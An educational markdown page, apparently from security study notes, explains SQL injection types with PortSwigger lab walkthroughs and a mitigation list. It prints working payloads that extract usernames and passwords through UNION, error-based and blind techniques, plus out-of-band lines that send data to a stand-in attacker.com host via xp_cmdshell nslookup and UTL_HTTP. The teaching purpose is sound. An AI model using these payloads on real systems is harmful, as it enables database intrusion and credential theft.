[Home](../README.md) / [OWASP](README.md)

# 3b. SQL injection

> **In plain words:** Text typed into a page changes the question the site asks its database.

**On this page:** [What it is](#what-it-is) · [A first example](#a-first-example) · [Types at a glance](#types-at-a-glance) · [1. In-band SQLi](#1-in-band-sqli) · [2. Blind SQLi](#2-blind-sqli) · [3. Out-of-band SQLi](#3-out-of-band-sqli) · [Mitigation](#mitigation)

## What it is

SQL injection (SQLi) lets an attacker change the queries an application sends to its database. It can expose:

1. Passwords
2. Credit card details
3. Personal information

## A first example

The page normally shows released gifts. The attacker sends:

```text
https://insecure-website.com/products?category=Gifts'+OR+1=1--
```

The database then receives:

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

- `'` closes the original text.
- `OR 1=1` is always true.
- `--` turns the rest into a comment.

As a result, unreleased products appear too.

## Types at a glance

| Type | How the answer comes back |
|---|---|
| In-band | Directly in the page |
| Blind | Through small differences or delays |
| Out-of-band | Through another channel, such as DNS |

## 1. In-band SQLi

### Error-based

The attacker makes the database show an error that contains data.

**Lab: visible error-based SQL injection** ([PortSwigger](https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based))

1. Click a product, find the `TrackingId` cookie in Burp and add a single quote. An error appears.
2. Try a cast. The error says the condition must be a boolean:

```sql
TrackingId=ogAZZfxtOKUELbuJ' AND CAST((SELECT 1) AS int)--
```

3. Turn it into a comparison and ask for usernames. The error now complains about multiple rows or too little space:

```sql
TrackingId=ogAZZfxtOKUELbuJ' AND 1=CAST((SELECT username FROM users) AS int)--
```

4. Remove the original ID to save space and limit the result to one row. The error shows the admin username:

```sql
TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```

5. Ask for the password in the same way:

```sql
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

### UNION-based

`UNION` joins the attacker's results to the original results:

```sql
SELECT a, b FROM table1 UNION SELECT c, d FROM table2
```

Both queries need the same number of columns, with compatible data types.

1. **Find the number of columns.** Add `NULL` values until the error disappears, or raise the `ORDER BY` number until an error appears:

```sql
'+UNION+SELECT+NULL--
'+UNION+SELECT+NULL,NULL--
' ORDER BY 1--
' ORDER BY 2--
```

2. **Find a text column.** Move a test word through each position. An error means that column does not accept text:

```sql
'+UNION+SELECT+'abcdef',NULL,NULL--
'+UNION+SELECT+NULL,'abcdef',NULL--
```

3. **Read the data:**

```sql
' UNION SELECT username, password FROM users--
```

4. **If only one column accepts text,** join the values:

```sql
' UNION SELECT username || '~' || password FROM users--
```

**Database differences**

- **Oracle** needs a table: `' UNION SELECT NULL FROM DUAL--`
- **MySQL** needs a space after `--`, or use `#`.
- More in the [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

## 2. Blind SQLi

The page shows neither the results nor the errors, so the attacker asks yes-or-no questions.

### Boolean-based

In this lab, a "Welcome back" message appears only when the condition is true.

1. Confirm a true condition: `TrackingId=xyz' AND '1'='1`
2. Confirm a false condition: `TrackingId=xyz' AND '1'='2`
3. Check that the `users` table exists:

```sql
TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a
```

4. Check that the administrator exists:

```sql
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a
```

5. Find the password length by raising the number:

```sql
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a
```

6. Find each character by changing the position and the letter:

```sql
TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a
TrackingId=xyz' AND (SELECT SUBSTRING(password,2,1) FROM users WHERE username='administrator')='a
```

### Time-based

The query tells the database to wait. A slow reply means "true". It works without any visible change, but it is slow.

```sql
' AND SLEEP(10)-- -
' OR SLEEP(9)-- -
```

> `OR SLEEP()` can run once for every row and may overload the database. Prefer `AND`.

## 3. Out-of-band SQLi

The database sends the answer to a server that the attacker controls.

### Over DNS (SQL Server)

The data becomes part of a domain name that the database looks up. This is the idea in simplified form, not a ready-to-run command:

```sql
'; exec xp_cmdshell('nslookup <DATA>.attacker.com') --
```

If the database is called `testdb`, the attacker's DNS server sees a lookup for `testdb.attacker.com`.

### Over HTTP (Oracle)

```sql
'; SELECT UTL_HTTP.REQUEST('http://attacker.com/?data=' || (SELECT user FROM dual)) FROM dual; --
```

The attacker's web server receives the database user name in the URL.

## Mitigation

- **Use prepared statements** (parameterized queries). This is the main fix.
- Avoid building SQL by joining text.
- Validate type, length and allowed values.
- Give the database account the least access it needs.
- Hide detailed database errors.
- Use safe stored procedures without dynamic SQL.
- Add a WAF as a second layer.
- Keep the database and frameworks updated.

For commands and longer payloads, see [SQLMap and SQLi](../nothing-much/17-sqlmap-and-sqli.md).

---

Previous: [3a. Directory traversal](03a-directory-traversal.md) | Next: [3c. HTML injection](03c-html-injection.md)
